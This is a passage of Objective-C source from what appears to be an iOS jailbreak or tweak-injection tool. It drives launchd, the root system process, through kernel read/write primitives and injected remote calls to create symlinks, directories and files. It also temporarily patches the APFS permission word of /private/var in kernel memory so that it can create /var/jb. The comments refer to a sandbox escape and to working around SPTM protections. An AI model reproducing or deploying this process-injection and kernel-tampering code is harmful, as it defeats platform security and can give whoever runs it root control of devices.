    if (modeWordOut) *modeWordOut = foundWord;
    return YES;
}


// --- AdvancedExec Stage 3: launchd root helper via the Duo executor --------
// Runs plain libc file operations inside launchd (pid 1, uid 0, unsandboxed)
// when SPTM blocks in-process credential mutation. Each helper invocation is
// serialized behind the recursive KRW lock and restores the Duo worker state.

typedef struct {
    BOOL ready;
} TCRootHelperSession;

static BOOL TCRootHelperCallName(TCRootHelperSession *session, const char *name,
                                 const uint64_t args[8], uint64_t *result,
                                 NSError **error) {
    uint64_t callArgs[8] = {0};
    if (args) memcpy(callArgs, args, sizeof(callArgs));
    uint64_t out = 0;
    NSError *callError = nil;
    if (!krw_duo_general_call_name(name, callArgs, &out, &callError)) {
        if (error) *error = callError ?: TCSandboxError(70,
            [NSString stringWithFormat:@"launchd helper %s failed", name]);
        return NO;
    }
    if (result) *result = out;
    return YES;
}

static BOOL TCRootHelperStart(TCRootHelperSession *session,
                              RCDuoWorkerIO *ioOut, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready || !krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = TCSandboxError(70,
            @"launchd root helper needs a ready Terminus/Duo session");
        return NO;
    }
    // Resolve launchd as the Duo target. pid 1 is explicitly permitted here
    // only for AdvancedExec's Stage-3 root helper, never for tweak injection.
    TCSetDuoInjectionTarget(1, "launchd");
    NSError *pacError = nil;
    if (!krw_duo_pac_self_test(NULL, &pacError)) {
        if (error) *error = pacError;
        return NO;
    }
    TCKRWLock();
    [kernel prepareDuoSession];
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    usleep(120000);
    RCDuoWorkerIO io = {.fd = -1};
    NSError *operationError = nil;
    if (!RCDuoWorkerIOConnect(&io, NULL, &operationError) ||
        !krw_duo_attach_worker_io(&io, &operationError)) {
        if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
            RCDuoWorkerIOQuiesce(&io, NULL);
            RCDuoWorkerIOClose(&io);
        }
        if (error) *error = operationError;
        [kernel restoreBulkSessionAfterDuo];
        TCKRWUnlock();
        return NO;
    }
    __block BOOL started = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block NSError *startError = nil;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        started = krw_duo_general_session_start(nil, &startError);
        dispatch_semaphore_signal(sem);
    });
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
    if (!started) {
        krw_duo_detach_worker_io();
        if (!krw_duo_worker_io_quarantined()) {
            RCDuoWorkerIOQuiesce(&io, NULL);
            RCDuoWorkerIOClose(&io);
        }
        if (error) *error = startError ?: TCSandboxError(71,
            @"launchd root helper session failed");
        [kernel restoreBulkSessionAfterDuo];
        TCKRWUnlock();
        return NO;
    }
    *ioOut = io;
    session->ready = YES;
    return YES;
}

static void TCRootHelperStop(TCRootHelperSession *session, RCDuoWorkerIO *io) {
    if (!session->ready) return;
    krw_duo_general_session_stop();
    krw_duo_detach_worker_io();
    if (io->fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(io, NULL);
        RCDuoWorkerIOClose(io);
    }
    [TCKernel.shared restoreBulkSessionAfterDuo];
    TCKRWUnlock();
    session->ready = NO;
}

static BOOL TCRootHelperAllocString(const char *string, uint64_t *remoteOut,
                                    NSError **error) {
    if (!string) return NO;
    size_t length = strlen(string) + 1;
    uint64_t mallocArgs[8] = {length, 0, 0, 0, 0, 0, 0, 0};
    uint64_t remote = 0;
    if (!TCRootHelperCallName(NULL, "malloc", mallocArgs, &remote, error) ||
        !remote) {
        return NO;
    }
    if (!krw_duo_general_write(remote, string, length, error)) {
        uint64_t freeArgs[8] = {remote, 0, 0, 0, 0, 0, 0, 0};
        uint64_t ignored = 0;
        TCRootHelperCallName(NULL, "free", freeArgs, &ignored, nil);
        return NO;
    }
    *remoteOut = remote;
    return YES;
}

static void TCRootHelperFreeString(uint64_t remote) {
    if (!remote) return;
    uint64_t args[8] = {remote, 0, 0, 0, 0, 0, 0, 0};
    uint64_t ignored = 0;
    TCRootHelperCallName(NULL, "free", args, &ignored, nil);
}

static int TCRootHelperRemoteErrno(NSError **error) {
    uint64_t errPtr = 0;
    uint64_t zero[8] = {0};
    if (!TCRootHelperCallName(NULL, "__error", zero, &errPtr, nil) || !errPtr)
        return 0;
    int err = 0;
    if (!krw_duo_general_read(errPtr, &err, sizeof(err), error)) return 0;
    return err;
}

static BOOL TCRootHelperRunBlock(NSString *(^body)(NSError **error),
                                 NSError **error) {
    TCRootHelperSession session = {0};
    RCDuoWorkerIO io = {.fd = -1};
    if (!TCRootHelperStart(&session, &io, error)) return NO;
    NSError *bodyError = nil;
    NSString *failure = body(&bodyError);
    if (bodyError && error && !*error) *error = bodyError;
    TCRootHelperStop(&session, &io);
    if (failure.length) {
        if (error) *error = TCSandboxError(72, failure);
        return NO;
    }
    return YES;
}

BOOL TCAdvancedExecRootCreateSymlink(NSString *targetPath, NSString *linkPath,
                                     NSError **error) {
    if (!targetPath.length || !linkPath.length) {
        if (error) *error = TCSandboxError(73, @"symlink paths are empty");
        return NO;
    }
    return TCRootHelperRunBlock(^NSString *(NSError **bodyError) {
        uint64_t targetRemote = 0, linkRemote = 0;
        if (!TCRootHelperAllocString(targetPath.UTF8String, &targetRemote, bodyError) ||
            !TCRootHelperAllocString(linkPath.UTF8String, &linkRemote, bodyError)) {
            TCRootHelperFreeString(targetRemote);
            TCRootHelperFreeString(linkRemote);
            return @"could not allocate launchd symlink strings";
        }
        uint64_t args[8] = {targetRemote, linkRemote, 0, 0, 0, 0, 0, 0};
        uint64_t rc = 0;
        BOOL ok = TCRootHelperCallName(NULL, "symlink", args, &rc, bodyError);
        int savedErrno = ok && rc != 0 ? TCRootHelperRemoteErrno(nil) : 0;
        TCRootHelperFreeString(targetRemote);
        TCRootHelperFreeString(linkRemote);
        if (!ok) return @"launchd symlink call failed";
        if (rc != 0)
            return [NSString stringWithFormat:@"launchd symlink failed: %s",
                strerror(savedErrno ?: errno)];
        return nil;
    }, error);
}

BOOL TCAdvancedExecRootEnsureDirectory(NSString *path, uint32_t mode,
                                       NSError **error) {
    if (!path.length) {
        if (error) *error = TCSandboxError(74, @"directory path is empty");
        return NO;
    }
    return TCRootHelperRunBlock(^NSString *(NSError **bodyError) {
        uint64_t pathRemote = 0;
        if (!TCRootHelperAllocString(path.UTF8String, &pathRemote, bodyError))
            return @"could not allocate launchd directory string";
        uint64_t args[8] = {pathRemote, mode ? mode : 0755, 0, 0, 0, 0, 0, 0};
        uint64_t rc = 0;
        BOOL ok = TCRootHelperCallName(NULL, "mkdir", args, &rc, bodyError);
        int savedErrno = ok && rc != 0 ? TCRootHelperRemoteErrno(nil) : 0;
        TCRootHelperFreeString(pathRemote);
        if (!ok) return @"launchd mkdir call failed";
        if (rc != 0 && savedErrno != EEXIST)
            return [NSString stringWithFormat:@"launchd mkdir failed: %s",
                strerror(savedErrno ?: errno)];
        return nil;
    }, error);
}

BOOL TCAdvancedExecRootWriteFile(NSString *path, NSData *data,
                                 NSError **error) {
    if (!path.length || !data) {
        if (error) *error = TCSandboxError(75, @"file path/data missing");
        return NO;
    }
    return TCRootHelperRunBlock(^NSString *(NSError **bodyError) {
        uint64_t pathRemote = 0;
        if (!TCRootHelperAllocString(path.UTF8String, &pathRemote, bodyError))
            return @"could not allocate launchd path string";
        // O_WRONLY | O_CREAT | O_TRUNC == 0x601 on Darwin
        uint64_t openArgs[8] = {pathRemote, 0x601, 0644, 0, 0, 0, 0, 0};
        uint64_t fd = 0;
        BOOL ok = TCRootHelperCallName(NULL, "open", openArgs, &fd, bodyError);
        int savedErrno = ok && (int64_t)fd < 0 ? TCRootHelperRemoteErrno(nil) : 0;
        TCRootHelperFreeString(pathRemote);
        if (!ok) return @"launchd open call failed";
        if ((int64_t)fd < 0)
            return [NSString stringWithFormat:@"launchd open failed: %s",
                strerror(savedErrno ?: errno)];
        const uint8_t *bytes = data.bytes;
        NSUInteger remaining = data.length;
        NSUInteger offset = 0;
        while (remaining > 0) {
            NSUInteger chunk = MIN(remaining, (NSUInteger)65536);
            uint64_t bufferRemote = 0;
            uint64_t mallocArgs[8] = {chunk, 0, 0, 0, 0, 0, 0, 0};
            if (!TCRootHelperCallName(NULL, "malloc", mallocArgs, &bufferRemote,
                                      bodyError) || !bufferRemote) {
                break;
            }
            if (!krw_duo_general_write(bufferRemote, bytes + offset, chunk,
                                       bodyError)) {
                TCRootHelperFreeString(bufferRemote);
                break;
            }
            uint64_t writeArgs[8] = {fd, bufferRemote, chunk, 0, 0, 0, 0, 0};
            uint64_t written = 0;
            BOOL writeOK = TCRootHelperCallName(NULL, "write", writeArgs,
                                                &written, bodyError);
            TCRootHelperFreeString(bufferRemote);
            if (!writeOK || (int64_t)written <= 0) break;
            offset += (NSUInteger)(int64_t)written;
            remaining -= (NSUInteger)(int64_t)written;
        }
        uint64_t closeArgs[8] = {fd, 0, 0, 0, 0, 0, 0, 0};
        uint64_t ignored = 0;
        TCRootHelperCallName(NULL, "close", closeArgs, &ignored, nil);
        if (remaining != 0)
            return @"launchd root file write was incomplete";
        return nil;
    }, error);
}

BOOL TCAdvancedExecPrepareRootEnvironment(NSError **error) {
    NSFileManager *fm = NSFileManager.defaultManager;
    NSString *root = TCVirtualFS.shared.rootPath;
    NSString *jbRoot = TCVirtualFS.shared.jbRootPath;
    [fm createDirectoryAtPath:jbRoot withIntermediateDirectories:YES
                   attributes:nil error:nil];

    // Target processes (SpringBoard/Preferences/apps) must be able to traverse
    // our shared root and load the shims/dylibs from it. A restrictive umask
    // or a container-created root otherwise produces EPERM on dlopen().
    chmod(root.fileSystemRepresentation, 0755);
    chmod(TCVirtualFS.shared.rootfsPath.fileSystemRepresentation, 0755);
    NSString *shims = [root stringByAppendingPathComponent:@"Shims"];
    NSArray<NSString *> *shimNames = @[
        @"TweakCorePathShim.dylib", @"TweakCoreCompat.dylib",
        @"TweakCoreHook.dylib", @"TweakCorePrefsLoader.dylib",
        @"TweakCoreRemoteCall.dylib"
    ];
    for (NSString *name in shimNames)
        chmod([shims stringByAppendingPathComponent:name].fileSystemRepresentation, 0755);

    // Optional convenience link to the active TweakCore root.
    if (![root isEqualToString:@"/var/mobile/TweakCore"]) {
        struct stat st = {0};
        if (lstat("/var/mobile/TweakCore", &st) != 0 && errno == ENOENT) {
            if (symlink(root.fileSystemRepresentation, "/var/mobile/TweakCore") != 0) {
                NSError *linkError = nil;
                TCAdvancedExecRootCreateSymlink(root, @"/var/mobile/TweakCore", &linkError);
            }
        }
    }

    // Real /var/jb link points at the translated fakeroot.
    struct stat jbSt = {0};
    if (lstat("/var/jb", &jbSt) == 0) {
        [TCFastExecRecordMetric(@"advancedexec.root.ready", 1)];
        return YES;
    }
    if (errno != ENOENT) {
        if (error) *error = TCSandboxError(40, @"could not inspect /var/jb");
        [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
        return NO;
    }
    // Fast attempt: if the sandbox escape gave us enough access, a direct
    // symlink can succeed without the APFS metadata dance at all.
    if (symlink(jbRoot.fileSystemRepresentation, "/var/jb") == 0) {
        [TCFastExecRecordMetric(@"advancedexec.root.direct", 1)];
        return YES;
    }
    int directErrno = errno;
    int fd = open("/private/var", O_RDONLY | O_DIRECTORY);
    if (fd < 0) {
        if (error) *error = TCSandboxError(41,
            [NSString stringWithFormat:@"open /private/var failed: %s", strerror(errno)]);
        [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
        return NO;
    }
    uint64_t vnode = 0;
    BOOL gotVnode = TCVnodeForFD(fd, &vnode);
    close(fd);
    if (!gotVnode) {
        if (error) *error = TCSandboxError(42, @"could not resolve /private/var vnode");
        [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
        return NO;
    }
    uint64_t fsnode = 0;
    int modeOffset = -1;
    uint64_t originalWord = 0;
    if (!TCAPFSFindModeField(vnode, "/private/var", &fsnode, &modeOffset,
                             &originalWord)) {
        // Stage 3: ask launchd (uid 0, unsandboxed) to create the link.
        NSError *helperError = nil;
        if (TCAdvancedExecRootCreateSymlink(jbRoot, @"/var/jb", &helperError)) {
            gTCRootChainMode = @"launchd-helper";
            [TCFastExecRecordMetric(@"advancedexec.root.launchd_symlink", 1)];
            return YES;
        }
        if (error) *error = TCSandboxError(43,
            [NSString stringWithFormat:
                @"/private/var APFS discovery failed (%d %s); launchd helper: %@",
                directErrno, strerror(directErrno),
                helperError.localizedDescription ?: @"unavailable"]);
        [TCFastExecRecordMetric(@"advancedexec.root.discovery_failed", 1)];
        return NO;
    }
    uint16_t originalMode = (uint16_t)(originalWord & 0xffff);
    uint64_t modeAddress = fsnode + (uint64_t)modeOffset;
    uint64_t aligned = modeAddress & ~UINT64_C(7);
    unsigned shift = (unsigned)((modeAddress & 7) * 8);
    uint64_t alignedWord = 0;
    if (!TCReadBuffer(aligned, &alignedWord, sizeof(alignedWord)) ||
        shift > 48) {
        if (error) *error = TCSandboxError(44, @"invalid APFS mode word");
        [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
        return NO;
    }
    uint64_t originalAlignedWord = alignedWord;
    uint16_t writableMode = originalMode | 0777;
    uint64_t mask = UINT64_C(0xffff) << shift;
    uint64_t updatedWord = (alignedWord & ~mask) |
                           ((uint64_t)writableMode << shift);
    BOOL created = NO;
    int linkRc = -1;
    if (TCWrite64Checked(aligned, updatedWord)) {
        sync();
        linkRc = symlink(jbRoot.fileSystemRepresentation, "/var/jb");
        created = (linkRc == 0);
        // Restore original owner/mode unconditionally.
        BOOL restored = TCWrite64Checked(aligned, originalAlignedWord);
        sync();
        if (!restored) {
            if (error) *error = TCSandboxError(45,
                @"failed to restore /private/var mode after creating /var/jb");
            [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
            return NO;
        }
    }
    if (!created) {
        struct stat again = {0};
        if (lstat("/var/jb", &again) != 0) {
            NSError *helperError = nil;
            if (TCAdvancedExecRootCreateSymlink(jbRoot, @"/var/jb", &helperError)) {
                gTCRootChainMode = @"launchd-helper";
                [TCFastExecRecordMetric(@"advancedexec.root.launchd_symlink", 1)];
                return YES;
            }
            if (error) *error = TCSandboxError(46,
                [NSString stringWithFormat:
                    @"could not create /var/jb symlink: %s (rc=%d); helper: %@",
                    strerror(errno), linkRc,
                    helperError.localizedDescription ?: @"unavailable"]);
            [TCFastExecRecordMetric(@"advancedexec.root.failed", 1)];
            return NO;
        }
    }
    [TCFastExecRecordMetric(@"advancedexec.root.created", 1)];
    return YES;
}
